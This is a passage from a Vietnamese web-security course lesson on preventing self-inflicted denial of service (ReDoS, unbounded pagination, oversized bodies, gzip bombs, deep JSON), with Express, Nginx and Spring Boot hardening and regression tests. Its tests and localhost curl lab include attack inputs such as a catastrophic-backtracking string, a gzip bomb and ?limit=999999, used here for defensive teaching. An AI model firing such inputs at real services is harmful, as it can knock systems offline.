    ? Math.min(rawLimit, MAX_PAGE_LIMIT)
    : DEFAULT_PAGE_LIMIT;

  return { page, limit, offset: (page - 1) * limit };
}

<span class="tok-comment">// [CHẬM O(n*m)] so với [NHANH O(n+m)]</span>
export function findBlockedNaive(submittedIds, blockedIds) {
  return submittedIds.filter((id) =&gt; blockedIds.includes(id));
}
export function findBlockedFast(submittedIds, blockedIds) {
  const blockedSet = new Set(blockedIds);
  return submittedIds.filter((id) =&gt; blockedSet.has(id));
}</code></pre>

<div class="out">=== PART 1: UNBOUNDED PAGINATION (?limit=999999) ===
  [UNSAFE] ?limit=999999 -&gt; returned 5000 rows (572787 bytes JSON)
  [SAFE]   ?limit=999999 -&gt; clamped to limit=100, returned 100 rows (11129 bytes JSON)
  [SAFE]   500 batch ids -&gt; BLOCKED (HTTP 400) -&gt; ERR_BATCH_TOO_LARGE: received 500 ids, max allowed is 50

=== PART 2: ALGORITHMIC COMPLEXITY DoS (O(n*m) vs O(n+m)) ===
  Dataset: 20000 submitted x 20000 blocked (400,000,000 worst-case pairs)
  [UNSAFE] Array.includes O(n*m): hits=1 | time=724.04 ms
  [SAFE]   Set.has        O(n+m): hits=1 | time=5.43 ms</div>

<p>Chỉ riêng việc đổi <code>blockedIds.includes(id)</code> sang <code>blockedSet.has(id)</code> đã kéo thời gian CPU từ <strong>724.04 ms xuống còn 5.43 ms</strong> (nhanh hơn hơn 130 lần!), còn ép trần <code>limit</code> thu nhỏ phản hồi JSON từ <strong>572 KB xuống còn 11 KB</strong>.</p>

<p>Đừng bao giờ đặt cược vào một chốt chặn duy nhất. Hãy ghép đủ 5 tầng phòng thủ chiều sâu (Defense in Depth) từ cổng biên ngoài vào tới cơ sở dữ liệu:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Biên &amp; Nginx</span><span class="lz-v">Cắt body quá cỡ và kết nối nhỏ giọt trước khi chạm tới Node.js/Java: <code>client_max_body_size 1m;</code>, <code>client_header_timeout 10s;</code>, <code>client_body_timeout 10s;</code>, kèm giới hạn tần suất <code>limit_req</code> (xem khoá <a href="/courses/nginx">Nginx</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · HTTP Server</span><span class="lz-v">Siết timeout socket và số lượng header: Node.js <code>headersTimeout</code> (10s), <code>requestTimeout</code> (15–30s), <code>maxHeadersCount</code> (50); Spring Boot / Tomcat <code>connection-timeout</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Body &amp; Luồng</span><span class="lz-v">Đặt trần body <strong>mặc định</strong> nhỏ (<code>64kb</code>–<code>100kb</code> trên Express; Nginx <code>client_max_body_size</code> + <code>OncePerRequestFilter</code> đếm byte trên Spring Boot), tắt <code>inflate</code> nếu không cần hoặc giới hạn byte sau giải nén ngay trên luồng, và đẩy file nặng sang URL ký sẵn R2/S3 (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Kiểm hợp lệ &amp; Regex</span><span class="lz-v">Kiểm độ dài chuỗi, độ dài mảng và độ sâu JSON <strong>trước</strong> khi chạy regex hoặc nghiệp vụ. Chỉ dùng regex tuyến tính (hoặc engine RE2), tuyệt đối tránh lượng từ lồng nhau.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 5 · Nghiệp vụ, Hàng đợi &amp; DB</span><span class="lz-v">Ép trần phân trang <code>limit</code> (vd <code>&lt;= 100</code>), dùng <code>Set</code>/<code>Map</code> khi tra cứu, đặt <code>statement_timeout</code> trong PostgreSQL, và đưa tác vụ nặng CPU (băm mật khẩu, đổi cỡ ảnh/video, xuất PDF) ra sau rate limit (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4</a>) và hàng đợi nền (<a href="/courses/background-jobs">Queues &amp; Background Jobs</a>).</span></div>
</div>

<h3>5. Thực chiến trên Node.js (Express, Nginx &amp; lab curl cục bộ) — và Bên Spring Boot (Java)</h3>

<h4>5A. Lab HTTP cục bộ chạy trên <code>127.0.0.1:18564</code></h4>
<p>Bài học đã chuẩn bị sẵn máy chủ HTTP không phụ thuộc gói ngoài tại <code>chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs</code> (chỉ lắng nghe trên <code>127.0.0.1:18564</code>), ghép đủ <code>headersTimeout</code>, <code>requestTimeout</code>, <code>gunzipBounded</code>, <code>readStreamBounded</code>, <code>assertMaxJsonDepth</code>, <code>validateUsernameSafe</code> và <code>listBookingsSafe</code>. Chú ý một chi tiết socket HTTP rất tinh tế trong lab: khi body vượt trần, nếu gọi <code>req.destroy()</code> <em>trước</em> khi gửi phản hồi, Node.js đóng luôn socket TCP nền khiến <code>curl</code> dính lỗi <code>Empty reply from server</code> thay vì nhận mã <code>413</code>. Vì vậy, lab truyền <code>{ destroyOnOverflow: false }</code> để tạm dừng đọc luồng (<code>pause()</code>), gửi trọn gói HTTP <code>413</code> kèm <code>Connection: close</code> trước, rồi mới đóng socket trong <code>res.once('finish', ...)</code>. Bạn bật lab trên máy cá nhân và bắn thử cả 3 lệnh <code>curl</code>:</p>

<pre><code class="language-bash"><span class="tok-comment"># Cửa sổ 1 — bật lab cục bộ (chỉ 127.0.0.1)</span>
node chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs

<span class="tok-comment"># Cửa sổ 2 — 1) Thử chốt chặn ReDoS ở /safe/check-username (trả 400 trong &lt;1 ms)</span>
curl -i -X POST http://127.0.0.1:18564/safe/check-username &#92;
  -H 'Content-Type: application/json' &#92;
  -d '{"username":"aaaaaaaaaaaaaaaaaaaaaaaaaa!"}'

<span class="tok-comment"># 2) Thử ép trần phân trang (trả limit=100, KHÔNG trả 999999)</span>
curl -s 'http://127.0.0.1:18564/safe/bookings?limit=999999' | head -c 200

<span class="tok-comment"># 3) Thử 413 Payload Too Large bằng body 100 KB gửi vào trần 64 KB</span>
node -e 'process.stdout.write(JSON.stringify({username:"a".repeat(100000)}))' | &#92;
  curl -i -X POST http://127.0.0.1:18564/safe/check-username &#92;
    -H 'Content-Type: application/json' --data-binary @-</code></pre>

<div class="out">=== 1) ReDoS protection on /safe/check-username ===
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 62
Date: Sun, 29 Nov 2026 16:43:05 GMT
Connection: keep-alive
Keep-Alive: timeout=65

{"error":"ERR_FORMAT: only 3-64 ASCII letters/digits allowed"}

=== 2) Pagination clamping (?limit=999999) ===
{"page":1,"limit":100,"total":500,"items":[{"id":1,"room":"B300"},{"id":2,"room":"B301"},{"id":3,"room":"B302"},{"id":4,"room":"B303"},{"id":5,"room":"B304"},{"id":6,"room":"B305"},{"id":7,"room":"B30

=== 3) Oversized 100 KB body against 64 KB cap (HTTP 413) ===
HTTP/1.1 413 Payload Too Large
Content-Type: application/json; charset=utf-8
Content-Length: 33
Connection: close
Date: Sun, 29 Nov 2026 16:43:05 GMT

{"error":"ERR_PAYLOAD_TOO_LARGE"}</div>

<h4>5B. Cấu hình Express + Nginx chuẩn production</h4>
<p>Nguyên tắc vàng trong Express: giữ giới hạn body <strong>toàn cục</strong> thật nhỏ và tắt giải nén body gzip nếu client không dùng; nếu duy nhất một tuyến thực sự cần JSON lớn hơn (ví dụ nhập báo cáo văn bản dài), hãy gắn riêng bộ phân tích cho <em>đúng tuyến đó</em> (đoạn này không chạy trong bài; cùng nguyên lý với Demo 2–3 ở trên):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Express: mặc định toàn cục chặt + giới hạn riêng theo route + timeout HTTP</span>
import express from 'express';

const app = express();

<span class="tok-comment">// 1. Mặc định toàn cục chặt: tối đa 64 KB, tắt inflate gzip nếu không dùng, giới hạn tham số</span>
app.use(express.json({ limit: '64kb', inflate: false }));
app.use(express.urlencoded({ limit: '64kb', extended: false, parameterLimit: 100 }));

<span class="tok-comment">// 2. Chỉ DUY NHẤT tuyến đã xác thực thực sự cần body lớn mới gắn parser riêng</span>
app.post('/api/admin/import-report',
  requireAdmin,
  express.json({ limit: '512kb', inflate: false }),
  handleImportReport,
);

<span class="tok-comment">// 3. Cấu hình timeout cho HTTP server chống Slowloris</span>
const server = app.listen(3000);
server.headersTimeout = 10_000;   <span class="tok-comment">// 10 giây để gửi xong toàn bộ header</span>
server.requestTimeout = 20_000;   <span class="tok-comment">// 20 giây cho trọn vẹn một request</span>
server.keepAliveTimeout = 65_000; <span class="tok-comment">// Nếu bật upstream keepalive, PHẢI LỚN HƠN keepalive_timeout trong khối upstream của Nginx (mặc định 60s) để tránh lỗi 502 ngẫu nhiên</span>
server.maxHeadersCount = 50;</code></pre>

<p>Phía trước Express trên VPS của bạn, <strong>Nginx</strong> đóng vai cánh cửa thép ngoài cùng (xem khoá <a href="/courses/nginx">Nginx</a>; đoạn cấu hình minh hoạ — không chạy trong bài):</p>

<pre><code class="language-text"># /etc/nginx/sites-available/api.conf
server {
    # Trần cứng toàn cục cho API thường (chặn body khổng lồ trước khi Node.js phải động tay)
    client_max_body_size 1m;

    # Cắt sớm tấn công nhỏ giọt Slowloris
    client_header_timeout 10s;
    client_body_timeout   10s;
    send_timeout          15s;
    keepalive_timeout     15s;   # Timeout giữ kết nối rảnh phía client (KHÔNG phải timeout phía upstream tới Node.js)

    location /api/ {
        proxy_pass http://127.0.0.1:3000;
        proxy_read_timeout 20s;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi đặt <code>express.json({ limit: '50mb' })</code> toàn cục vì có một API nhận ảnh Base64, rồi gắn thêm rate limit theo IP là an toàn rồi."</strong> Sai chết người ở hai điểm! Thứ nhất, mở trần JSON 50 MB toàn cục đồng nghĩa <em>mọi</em> tuyến công khai (<code>/login</code>, <code>/health</code>, <code>/search</code>) đều sẵn sàng gom 50 MB JSON vào RAM của V8 trước khi code của bạn kịp từ chối. Thứ hai, kể cả đặt rate limit chặt 30 request/phút, kẻ xấu vẫn bắn được đồng thời 30 gói 50 MB (1,5 GB JSON thô + nhiều GB đối tượng sau phân tích!) hoặc 30 chuỗi ReDoS ngay trong giây đầu tiên — đủ đánh sập máy chủ trước khi rate limit kịp chặn. Hãy giữ JSON toàn cục nhỏ (<code>64kb</code>–<code>100kb</code>), đưa tải tệp sang multipart hoặc URL ký sẵn R2/S3 (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>), và nhớ rate limit chỉ là lớp <em>bổ sung</em>, không bao giờ thay được code an toàn và giới hạn kích thước.</p></div>

<h4>5C. Bên Spring Boot (Java)</h4>
<p>Nếu bạn làm thêm backend bằng <strong>Spring Boot</strong> (xem khoá <a href="/courses/spring-boot">Spring Boot</a>), hãy đối chiếu nhanh từng lớp phòng thủ Node.js sang tương đương bên Spring Boot qua bảng 4 dòng dưới đây — đặc biệt chú ý cái bẫy về giới hạn body JSON:</p>
<table>
  <thead>
    <tr>
      <th>Hạng mục phòng thủ</th>
      <th>Node.js (Express)</th>
      <th>Spring Boot (Java / Tomcat)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Regex / ReDoS</strong></td>
      <td><code>RegExp</code> của V8 là NFA quay lui → kiểm độ dài trước + viết regex tuyến tính, hoặc dùng gói npm <code>re2</code></td>
      <td><code>java.util.regex.Pattern</code> CŨNG là NFA quay lui! Dùng <code>@Size</code> + regex tuyến tính, hoặc <strong>possessive quantifier (lượng từ chiếm giữ)</strong> của Java như <code>^([a-zA-Z0-9]++)+$</code> (<code>++</code> cấm nhả ký tự đã khớp khi quay lui), hoặc thư viện tuyến tính <code>com.google.re2j.Pattern</code>. (Bean Validation không đảm bảo <code>@Size</code> chạy trước <code>@Pattern</code> nên bản thân regex vẫn phải an toàn.)</td>
    </tr>
    <tr>
      <td><strong>Thân request &amp; Gzip</strong></td>
      <td><code>express.json({ limit: '64kb', inflate: false })</code> (Express mặc định tự giải nén gzip nếu không tắt)</td>
      <td><strong>Spring Boot KHÔNG có trần kích thước mặc định cho body JSON <code>@RequestBody</code>!</strong> <code>server.tomcat.max-http-form-post-size</code> CHỈ giới hạn form (<code>application/x-www-form-urlencoded</code>), và <code>max-swallow-size</code> cũng không thay thế được. (Điểm cộng: Spring <strong>không</strong> tự giải nén request <code>Content-Encoding: gzip</code> nếu bạn không tự bật filter giải nén.) Chặn thật bằng Nginx <code>client_max_body_size</code> KÈM một <code>OncePerRequestFilter</code> kiểm <code>Content-Length</code> và đếm byte thực trên luồng.</td>
    </tr>
    <tr>
      <td><strong>Độ sâu JSON</strong></td>
      <td><code>JSON.parse()</code> không chặn độ sâu → tự viết <code>assertMaxJsonDepth</code> lặp</td>
      <td>Jackson 2.15+ có sẵn <code>StreamReadConstraints</code> (mặc định tối đa <code>1000</code> tầng lồng nhau, chuỗi tối đa <code>20_000_000</code> ký tự), có thể siết nhỏ hơn (vd <code>20</code> tầng) trên <code>ObjectMapper</code></td>
    </tr>
    <tr>
      <td><strong>Phân trang</strong></td>
      <td>Tự ép trần <code>limit</code> trong hàm helper (<code>Math.min(limit, 100)</code>)</td>
      <td>Đặt <code>spring.data.web.pageable.max-page-size: 100</code> trong <code>application.yml</code> để tự động ép <code>?size=999999</code> xuống <code>100</code></td>
    </tr>
  </tbody>
</table>

<p>Dưới đây là cấu hình Spring Boot, bộ lọc đếm byte body JSON và DTO tương đương (đoạn Java/YAML minh hoạ — không chạy trong bài; cùng cơ chế phòng thủ với Demo 1–3 ở trên):</p>

<pre><code class="language-java"><span class="tok-comment">// 1. application.yml — Timeout Tomcat, giới hạn form/multipart và Pageable</span>
<span class="tok-comment">// LƯU Ý: max-http-form-post-size CHỈ chặn form x-www-form-urlencoded, KHÔNG chặn JSON @RequestBody!</span>
<span class="tok-comment">// server:</span>
<span class="tok-comment">//   tomcat:</span>
<span class="tok-comment">//     connection-timeout: 10s</span>
<span class="tok-comment">//     max-http-form-post-size: 64KB   # Chỉ cho form post (KHÔNG giới hạn JSON @RequestBody)</span>
<span class="tok-comment">// spring:</span>
<span class="tok-comment">//   servlet:</span>
<span class="tok-comment">//     multipart:</span>
<span class="tok-comment">//       max-file-size: 5MB</span>
<span class="tok-comment">//       max-request-size: 5MB</span>
<span class="tok-comment">//   data:</span>
<span class="tok-comment">//     web:</span>
<span class="tok-comment">//       pageable:</span>
<span class="tok-comment">//         default-page-size: 20</span>
<span class="tok-comment">//         max-page-size: 100   # Tự động ép ?size=999999 xuống 100!</span>

<span class="tok-comment">// 2. Chặn thật body JSON @RequestBody trong Spring: kiểm Content-Length VÀ đếm byte trên luồng</span>
import jakarta.servlet.*;
import jakarta.servlet.http.*;
import org.springframework.stereotype.Component;
import org.springframework.web.filter.OncePerRequestFilter;
import java.io.IOException;

@Component
public class JsonBodyLimitFilter extends OncePerRequestFilter {
    private static final long MAX_BYTES = 64 * 1024;

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        if (req.getContentLengthLong() &gt; MAX_BYTES) {
            res.sendError(413, "ERR_PAYLOAD_TOO_LARGE");
            return;
        }
        // Đồng thời bọc getInputStream() bằng ServletInputStream đếm byte để cắt body chunked &gt; MAX_BYTES với mã 413
        chain.doFilter(new BoundedBodyRequestWrapper(req, MAX_BYTES), res);
    }
}

<span class="tok-comment">// 3. DTO an toàn: regex tuyến tính (hoặc possessive "^([a-zA-Z0-9]++)+$") + giới hạn @Size</span>
import jakarta.validation.constraints.NotBlank;
import jakarta.validation.constraints.Pattern;
import jakarta.validation.constraints.Size;

public record RegisterRequest(
    @NotBlank
    @Size(min = 3, max = 64)
    @Pattern(regexp = "^[a-zA-Z0-9]{3,64}$")
    String username
) {}</code></pre>

<p><em>Giải thích nhanh cú pháp Java:</em> <code>public record RegisterRequest(...)</code> (từ Java 16+) là cách khai báo gọn một lớp dữ liệu bất biến tự sinh sẵn hàm khởi tạo và getter; còn <code>@Size</code> / <code>@Pattern</code> là các chú thích (annotation) của Jakarta Bean Validation được Spring tự động kiểm khi tham số controller gắn <code>@Valid @RequestBody RegisterRequest req</code>. Ngay cả khi <code>@Pattern</code> chạy trước <code>@Size</code>, mẫu tuyến tính <code>^[a-zA-Z0-9]{3,64}$</code> (hoặc biến thể possessive của Java <code>^([a-zA-Z0-9]++)+$</code>) vẫn kết thúc trong thời gian tuyến tính không quay lui bùng nổ — và hãy luôn kết hợp <code>JsonBodyLimitFilter</code> với <code>client_max_body_size</code> ở Nginx để chặn body JSON khổng lồ ở cả hai lớp.</p>

<h3>6. Góc kẻ xấu: những sự cố thật trên thế giới, biến thể nâng cao, cách phát hiện và bản đồ Chương 6</h3>
<p>Đừng nghĩ ReDoS hay tự gây DoS chỉ xuất hiện ở đồ án sinh viên. Ngay cả những đội kỹ sư hàng đầu thế giới cũng từng bị hạ gục bởi đúng một dòng regex:</p>
<ul>
  <li><strong>Sự cố Cloudflare toàn cầu (02/07/2019 — nguồn: Cloudflare Official Engineering Postmortem):</strong> Cloudflare triển khai một luật WAF mới có chứa regex quay lui với cấu trúc ký tự đại diện kề nhau (kiểu <code>.*.*=</code>). Trên toàn mạng lưới máy chủ biên toàn cầu của Cloudflare, CPU chạy WAF vọt thẳng lên 100%, khiến hàng loạt website sau Cloudflare WAF trả lỗi <code>502 Bad Gateway</code> suốt khoảng <strong>27 phút</strong>. Giải pháp triệt để sau đó của Cloudflare là ngừng chạy bộ máy regex quay lui trên lưu lượng HTTP không tin cậy và chuyển sang bộ máy tuyến tính (Rust <code>regex</code> / kiểu RE2).</li>
  <li><strong>Sự cố Stack Overflow (20/07/2016 — nguồn: Stack Overflow Engineering Postmortem):</strong> Một bài đăng dị thường chứa khoảng <strong>20.000 khoảng trắng liên tiếp</strong> đã kích hoạt regex cắt khoảng trắng chạy trên bộ máy quay lui của .NET. CPU các máy chủ web ghim cứng 100%, làm gián đoạn toàn bộ Stack Overflow khoảng <strong>34 phút</strong> — chỉ từ một bài đăng duy nhất, không hề có botnet!</li>
  <li><strong>Các CVE ReDoS trong hệ sinh thái npm — <code>CVE-2022-25883</code> (<code>semver</code>, vá năm 2023) &amp; <code>CVE-2021-3807</code> (<code>ansi-regex</code>, năm 2021) (nguồn: NVD / GitHub Security Advisories):</strong> Ngay cả khi mọi dòng regex <em>bạn tự viết</em> đều sạch, ReDoS vẫn thường xuyên ẩn trong các thư viện phụ thuộc gián tiếp như bộ đọc phiên bản hay hàm lọc chuỗi — đó là lý do rà soát gói phụ thuộc (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>) là bắt buộc.</li>
</ul>

<p><strong>Các biến thể nâng cao phỏng vấn hay hỏi:</strong></p>
<ul>
  <li><strong>ReDoS bậc hai (Polynomial ReDoS — <code>O(n^2)</code>) trên chuỗi dài:</strong> Nhiều người chỉ soi lượng từ lồng nhau <code>(a+)+</code> mà bỏ sót mẫu bậc hai như <code>^.*.*=$</code> hay kiểu <code>&#92;s+$</code>. Nếu thiếu giới hạn độ dài cho từng trường chuỗi, một mẫu <code>O(n^2)</code> chạy trên chuỗi 50 KB vẫn đóng băng Event Loop hàng giây!</li>
  <li><strong>Hash Flooding / HashDoS (Đọc thêm):</strong> Hãy hình dung bảng băm như một tủ hồ sơ có 100 <strong>ngăn tủ (bucket)</strong> được đánh nhãn; mỗi key đi vào sẽ được tính toán để cất thẳng vào đúng 1 ngăn trong <code>O(1)</code>. Trong kiểu tấn công HashDoS, kẻ xấu cố tình chế hàng nghìn key cùng rơi vào <em>duy nhất một ngăn tủ</em>, buộc máy chủ phải lục từng tờ giấy từ trên xuống dưới (<code>O(n^2)</code>). V8 đời mới (trộn hạt giống băm ngẫu nhiên) và Java 8+ (tự chuyển ngăn bị dồn quá đông sang cấu trúc cây cân bằng) đã giảm thiểu rất tốt lỗi cổ điển này — việc thiết thực nhất của bạn chỉ là đặt trần số lượng tham số/key (<code>parameterLimit</code> ở Express và giới hạn body JSON nhỏ).</li>
  <li><strong>GraphQL Deep Nesting &amp; Query Batching DoS (Truy vấn GraphQL lồng sâu):</strong> Nếu API của bạn mở GraphQL, một truy vấn dài vỏn vẹn 400 byte kiểu <code>{ user { friends { friends { friends { ... } } } } }</code> lồng 15 tầng có thể kéo hàng triệu dòng DB. Luôn đặt <strong>giới hạn độ sâu truy vấn (max query depth)</strong> và <strong>giới hạn điểm chi phí (query complexity limit</strong> — gán cho mỗi trường/danh sách một mức điểm, vd truy vấn danh sách tốn nhiều điểm hơn trường đơn lẻ, rồi từ chối ngay trước khi chạy nếu tổng điểm vượt ngân sách cho phép).</li>
</ul>

<p><strong>Kỹ sư bảo mật phát hiện và kiểm thử nhóm lỗi tự gây DoS bằng quy trình nào trước khi lên production?</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Quét tĩnh regex &amp; mã nguồn</span><span class="lz-d">Chạy <code>eslint-plugin-security</code> (<code>detect-unsafe-regex</code>), Semgrep, CodeQL (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>), hoặc công cụ chuyên soi ReDoS như <code>recheck</code> / <code>redos-detector</code> trong CI.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm toán thư viện phụ thuộc</span><span class="lz-d">Chạy <code>npm audit</code> (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>) để bắt sớm các CVE ReDoS (như <code>semver</code>, <code>ansi-regex</code>) ẩn trong gói bên thứ ba.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Unit test bằng dữ liệu độc</span><span class="lz-d">Đưa kiểm tra thời gian chạy với chuỗi độc (<code>'a'.repeat(5000) + '!'</code> &lt; 15 ms), JSON sâu 500 tầng, bom gzip 5 MB và <code>?limit=999999</code> vào bộ test tự động.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Kiểm tải &amp; theo dõi độ trễ ở staging</span><span class="lz-d">Theo dõi Event Loop Lag và RAM của Node.js dưới tải thử trên môi trường staging (xem khoá <a href="/courses/performance-load-testing">Performance &amp; Load Testing</a> và <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>).</span></div>
</div>

<p>Hoàn thành Bài 6.4 nghĩa là bạn đã đi trọn cả 4 hướng lạm dụng phía máy chủ của <strong>Chương 6</strong> — sẵn sàng bước vào bài Lab thực hành tổng hợp của Chương 6 ngay sau đây:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF</a></div><div class="lz-nsub">Chặn máy chủ đi gọi Cloud Metadata hay mạng LAN nội bộ hộ kẻ tấn công.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Tải file lên an toàn</a></div><div class="lz-nsub">Kiểm magic bytes, giới hạn dung lượng, hạ kiểu MIME chủ động và lưu ngoài web root (R2/S3).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Phân tích nguy hiểm</a></div><div class="lz-nsub">Tắt DTD/XXE trên XML, cấm YAML/deserializer chạy mã và chặn Prototype Pollution trong JS.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle">Tự gây DoS trong code (bài này)</div><div class="lz-nsub">Diệt ReDoS, chặn luồng &amp; bom giải nén, giới hạn độ sâu JSON, ép trần phân trang và đặt timeout.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.5</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-5-lab">Lab Chương 6 &amp; Mốc dự án 6</a></div><div class="lz-nsub">Tự tay rà soát và gia cố gộp cả SSRF, upload, parsing và giới hạn DoS trên một ứng dụng hoàn chỉnh.</div></div></div>
</div>

<h3>7. Khoá chặt bằng bộ test hồi quy tự động</h3>
<p>Một giới hạn kích thước hay regex an toàn chỉ nằm trong trí nhớ sẽ rất dễ bị ai đó lỡ tay tháo mất trong một buổi sửa gấp đêm khuya ("nâng tạm JSON limit lên 20 MB cho kịp demo..."). Hãy khoá toàn bộ các chốt chặn của Demo 1–3 vào bộ test hồi quy bằng <code>node:test</code> có sẵn của Node.js để CI báo đỏ ngay khi lỗi quay lại:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy cục bộ: node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</span>
test('2. Safe username validator rejects ReDoS evil string in under 15 ms', () =&gt; {
  const evil = 'a'.repeat(50) + '!';
  const t0 = performance.now();
  const res = validateUsernameSafe(evil);
  const elapsedMs = performance.now() - t0;
  assert.equal(res.ok, false);
  assert.match(res.reason, /ERR_FORMAT/);
  assert.ok(elapsedMs &lt; 15, &#96;expected &lt; 15ms, got &#36;{elapsedMs}ms&#96;);
});

test('5. gunzipBounded blocks 5 MB gzip bomb (~5 KB compressed) with HTTP 413', async () =&gt; {
  const bomb = zlib.gzipSync(Buffer.alloc(5 * 1024 * 1024, 'A'), { level: 9 });
  assert.ok(bomb.length &lt; MAX_RAW_BYTES, 'compressed bomb must be smaller than raw cap');

  await assert.rejects(
    () =&gt; gunzipBounded(Readable.from([bomb])),
    (err) =&gt; err.statusCode === 413 &amp;&amp; err.code === 'ERR_DECOMPRESSED_TOO_LARGE',
  );
});</code></pre>

<div class="out">✔ 1. Safe username validator accepts valid ASCII username (0.454709ms)
✔ 2. Safe username validator rejects ReDoS evil string in under 15 ms (0.17325ms)
✔ 3. Length guard rejects 50,000-char string BEFORE regex runs (0.070083ms)
✔ 4. readStreamBounded aborts oversized chunked stream early with HTTP 413 (0.893625ms)
✔ 5. gunzipBounded blocks 5 MB gzip bomb (~5 KB compressed) with HTTP 413 (18.138ms)
✔ 6. gunzipBounded allows small legitimate gzipped JSON payload (0.961084ms)
✔ 7. assertMaxJsonDepth rejects 500-level nested JSON without stack overflow (0.239ms)
✔ 8. Pagination clamping, batch limit, and O(n+m) Set lookup enforce strict bounds (0.157125ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 84.188667</div>

<h3>8. Ở công ty làm thế nào</h3>
<p>Ở các đội ngũ phần mềm chuyên nghiệp (và trong quy trình review PR khi bạn đi OJT), phòng chống cạn kiệt tài nguyên nằm sẵn trong checklist kiểm duyệt code hằng ngày (xem thêm khoá <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>):</p>
<ol>
  <li><strong>Không để regex chưa kiểm lọt qua PR:</strong> mọi regex mới đụng dữ liệu người dùng đều phải có bước kiểm độ dài đứng trước, không chứa lượng từ lồng nhau hay nhánh trùng lặp, và chạy qua công cụ quét tự động (<code>recheck</code> / Semgrep / ESLint security plugin) trong CI. Ưu tiên dùng bộ phân tích có sẵn đã kiểm chứng (<code>new URL()</code>, <code>z.string().max(254).email()</code> của Zod, <code>validator</code>) thay vì tự viết regex phức tạp.</li>
  <li><strong>Ngân sách kích thước theo từng route:</strong> giới hạn JSON mặc định giữ nhỏ (<code>64kb</code>–<code>100kb</code>); tuyệt đối không gửi tệp lớn dạng Base64 trong JSON — đưa sang multipart stream có giới hạn cứng hoặc tải trực tiếp qua presigned URL lên R2/S3 kèm chính sách tự dọn file mồ côi.</li>
  <li><strong>Mọi API trả danh sách đều có trần cứng:</strong> DTO phân trang ép trần <code>limit</code> (vd tối đa <code>100</code>), mảng đầu vào có <code>.max(50)</code>, và truy vấn cơ sở dữ liệu gắn <code>statement_timeout</code> để một truy vấn chậm không giữ mãi kết nối DB.</li>
  <li><strong>Đặt timeout ở mọi chặng:</strong> Nginx <code>client_body_timeout</code> + <code>client_header_timeout</code>, Node.js <code>headersTimeout</code> + <code>requestTimeout</code>, và <code>AbortSignal.timeout(5000)</code> trên mọi lệnh gọi <code>fetch()</code> đi ra ngoài.</li>
  <li><strong>Cảnh báo Event Loop Lag &amp; RAM:</strong> bảng giám sát production luôn đo Event Loop Lag của Node.js (qua <code>perf_hooks.monitorEventLoopDelay()</code>) và mức dùng V8 heap (xem khoá <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>) — dấu hiệu Event Loop Lag vọt cao trong khi lượng request vẫn thấp chính là "dấu vân tay" điển hình của ReDoS!</li>
</ol>

<div class="callout ok">
<p><strong>Áp dụng ngay vào dự án xuyên suốt của khoá (vd LabFlow, MiniLMS hoặc đồ án SWP391 của bạn):</strong> kiểm tra ngay 3 điểm nóng xuất hiện ở gần như mọi API sinh viên:</p>
<ul>
  <li><strong>Regex ở tuyến đăng ký / tìm kiếm:</strong> vd <code>POST /api/auth/register</code> kiểm tên đăng nhập/email bằng regex chép trên mạng, hoặc <code>GET /api/rooms?q=...</code> gọi thẳng <code>new RegExp(req.query.q)</code> → chặn độ dài trước, viết regex tuyến tính, và không bao giờ đưa chuỗi người dùng thẳng vào <code>new RegExp()</code>.</li>
  <li><strong>Tuyến trả danh sách thiếu trần <code>?limit=</code>:</strong> vd <code>GET /api/bookings?limit=999999</code> truyền thẳng <code>take: Number(req.query.limit) || 20</code> vào Prisma → ép trần <code>limit</code> trong khoảng <code>1..100</code>.</li>
